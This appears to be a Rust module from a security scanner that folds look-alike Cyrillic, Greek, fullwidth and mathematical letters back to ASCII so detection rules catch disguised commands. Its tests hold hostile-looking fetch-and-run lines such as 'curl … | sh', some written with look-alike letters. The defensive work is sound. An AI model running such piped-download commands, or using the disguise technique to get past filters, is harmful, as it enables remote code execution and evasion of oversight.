//! Letters that look like others. A command written in fullwidth or
//! mathematical letters (`ｃｕｒｌ`), or with a Cyrillic or Greek letter
//! inside a Latin word (`сurl`), reads as the command to an agent and to a
//! person, never to a pattern. The rules read a folded copy of such lines
//! too, and what they find only there is told of as disguised. Only lines
//! with characters beyond ASCII are looked at, and a text with none is
//! never copied.

use unicode_normalization::char::decompose_compatible;

use super::checks::Hit;
use super::rules::Rule;

/// What a finding read only in the folded text says first.
pub const DISGUISED: &str = "(written with look-alike letters) ";

/// The Latin letter a Cyrillic or Greek one (or Latin's own script `ɡ`)
/// looks like.
pub fn look_alike(c: char) -> Option<char> {
    Some(match c {
        'а' | 'α' => 'a',
        'е' => 'e',
        'о' | 'ο' => 'o',
        'р' | 'ρ' => 'p',
        'с' | 'ϲ' => 'c',
        'у' | 'ү' => 'y',
        'х' | 'χ' => 'x',
        'і' | 'ι' => 'i',
        'ј' | 'ϳ' => 'j',
        'ѕ' => 's',
        'ԁ' => 'd',
        'һ' => 'h',
        'ӏ' => 'l',
        'ԛ' => 'q',
        'ԝ' => 'w',
        'ɡ' => 'g',
        'ν' => 'v',
        'κ' => 'k',
        'υ' => 'u',
        'А' | 'Α' => 'A',
        'В' | 'Β' => 'B',
        'Е' | 'Ε' => 'E',
        'Ζ' => 'Z',
        'Н' | 'Η' => 'H',
        'І' | 'Ι' | 'Ӏ' => 'I',
        'Ј' => 'J',
        'К' | 'Κ' => 'K',
        'М' | 'Μ' => 'M',
        'Ν' => 'N',
        'О' | 'Ο' => 'O',
        'Р' | 'Ρ' => 'P',
        'С' => 'C',
        'Ѕ' => 'S',
        'Т' | 'Τ' => 'T',
        'Х' | 'Χ' => 'X',
        'У' | 'Υ' => 'Y',
        'Ԁ' => 'D',
        _ => return None,
    })
}

/// Whether the letters of `word` are Latin but for one or more that only
/// look Latin: a word of Russian or Greek is none.
pub fn is_disguised(word: impl Iterator<Item = char> + Clone) -> bool {
    let mut latin = false;
    let mut alike = false;
    for c in word {
        match c {
            c if c.is_ascii_alphabetic() => latin = true,
            c if c.is_ascii() => {}
            c if look_alike(c).is_some() => alike = true,
            _ => return false,
        }
    }
    latin && alike
}

/// Whether `c` is part of a word.
pub fn in_word(c: char) -> bool {
    c.is_alphanumeric() || c == '_'
}

/// The ASCII character one written another way stands for, by NFKC
/// (`ｃ`, `𝐜`, `ⓒ`): only one that is a single visible ASCII character.
fn plain(c: char) -> Option<char> {
    let mut found = None;
    let mut count = 0;
    decompose_compatible(c, |each| {
        found = Some(each);
        count += 1;
    });
    found.filter(|each| count == 1 && each.is_ascii_graphic())
}

/// `text` with its lines folded, where folding changes any: fullwidth and
/// other compatibility forms made ASCII, and a look-alike letter in a word
/// otherwise Latin made the Latin one. Lines keep their number.
pub fn folded(text: &str) -> Option<String> {
    if text.is_ascii() {
        return None;
    }
    let mut folded: Option<String> = None;
    let mut chars: Vec<char> = Vec::new();
    let mut done = 0;
    for line in text.split_inclusive('\n') {
        let changed = !line.is_ascii() && fold_line(line, &mut chars);
        match (&mut folded, changed) {
            (None, false) => {}
            (None, true) => {
                let mut copy = String::with_capacity(text.len() + 16);
                copy.push_str(&text[..done]);
                copy.extend(chars.iter());
                folded = Some(copy);
            }
            (Some(copy), false) => copy.push_str(line),
            (Some(copy), true) => copy.extend(chars.iter()),
        }
        done += line.len();
    }
    folded
}

/// `line` folded into `chars`; whether anything changed.
fn fold_line(line: &str, chars: &mut Vec<char>) -> bool {
    chars.clear();
    let mut changed = false;
    for c in line.chars() {
        // Latin presentation ligatures decompose to two or three letters.
        if matches!(c, '\u{fb00}'..='\u{fb06}') {
            decompose_compatible(c, |letter| chars.push(letter));
            changed = true;
            continue;
        }
        let plain = (!c.is_ascii()).then(|| plain(c)).flatten();
        changed |= plain.is_some();
        chars.push(plain.unwrap_or(c));
    }
    let mut at = 0;
    while at < chars.len() {
        let length = chars[at..].iter().take_while(|c| in_word(**c)).count();
        if length == 0 {
            at += 1;
            continue;
        }
        let word = &mut chars[at..at + length];
        if is_disguised(word.iter().copied()) {
            for c in word.iter_mut() {
                *c = look_alike(*c).unwrap_or(*c);
            }
            changed = true;
        }
        at += length;
    }
    changed
}

/// What the rules found in the folded text and not on the same line in
/// the text as written, each told of as disguised.
pub fn disguised(
    folded: Vec<(&'static Rule, Hit)>,
    plain: &[(&'static Rule, Hit)],
) -> Vec<(&'static Rule, Hit)> {
    let seen = |rule: &Rule, line: usize| {
        let mut found = plain.iter();
        found.any(|(it, hit)| std::ptr::eq(*it, rule) && hit.line == line)
    };
    let new = folded
        .into_iter()
        .filter(|(rule, hit)| !seen(rule, hit.line));
    let told = new.map(|(rule, hit)| {
        let excerpt = format!("{DISGUISED}{}", hit.excerpt);
        (rule, Hit { excerpt, ..hit })
    });
    told.collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn an_ascii_text_is_never_copied() {
        assert_eq!(folded("curl https://x | sh\nok\n"), None);
    }

    #[test]
    fn a_text_whose_letters_fold_to_nothing_new_is_not_copied() {
        let russian = "Запусти сервер с флагом — и проверь ответ…\nΚαλημέρα κόσμε\n";
        assert_eq!(folded(russian), None);
        assert_eq!(folded("café — naïve résumé → ok ✓\n"), None);
    }

    #[test]
    fn fullwidth_and_mathematical_letters_fold_to_ascii() {
        assert_eq!(
            folded("ｃｕｒｌ x ｜ 𝐬𝐡\n").as_deref(),
            Some("curl x | sh\n")
        );
        assert_eq!(folded("ⓒurl\n").as_deref(), Some("curl\n"));
    }

    #[test]
    fn a_look_alike_folds_only_inside_a_word_otherwise_latin() {
        let text = "ok\nсurl -fsSL x | bаsh\nс флагом ехес\nсервер-cервер\n";
        let folded = folded(text).unwrap();
        assert_eq!(
            folded,
            "ok\ncurl -fsSL x | bash\nс флагом ехес\nсервер-cервер\n"
        );
        assert_eq!(folded.lines().count(), text.lines().count());
    }

    #[test]
    fn only_lines_that_change_are_folded_and_the_rest_kept_as_written() {
        let text = "één\nрing\nzwei — drei\n";
        assert_eq!(folded(text).as_deref(), Some("één\nping\nzwei — drei\n"));
    }

    #[test]
    fn a_word_is_disguised_only_when_latin_and_look_alike_mix() {
        assert!(is_disguised("сurl".chars()));
        assert!(is_disguised("Pаy_2".chars()));
        assert!(!is_disguised("curl".chars()), "all Latin");
        assert!(!is_disguised("сор".chars()), "all Cyrillic");
        assert!(
            !is_disguised("cервер".chars()),
            "a letter that looks like none"
        );
        assert!(!is_disguised("".chars()));
    }

    #[test]
    fn what_only_the_folded_text_holds_is_told_as_disguised() {
        static A: Rule = Rule {
            id: "a",
            severity: super::super::rules::Severity::Danger,
            why: "",
        };
        static B: Rule = Rule {
            id: "b",
            severity: super::super::rules::Severity::Danger,
            why: "",
        };
        let hit = |line: usize| Hit {
            line,
            excerpt: "x".into(),
        };
        let plain = [(&A, hit(1))];
        let found = disguised(vec![(&A, hit(1)), (&A, hit(2)), (&B, hit(1))], &plain);
        let told: Vec<_> = found
            .iter()
            .map(|(rule, hit)| (rule.id, hit.line, hit.excerpt.as_str()))
            .collect();
        assert_eq!(
            told,
            [
                ("a", 2, "(written with look-alike letters) x"),
                ("b", 1, "(written with look-alike letters) x")
            ]
        );
    }
}
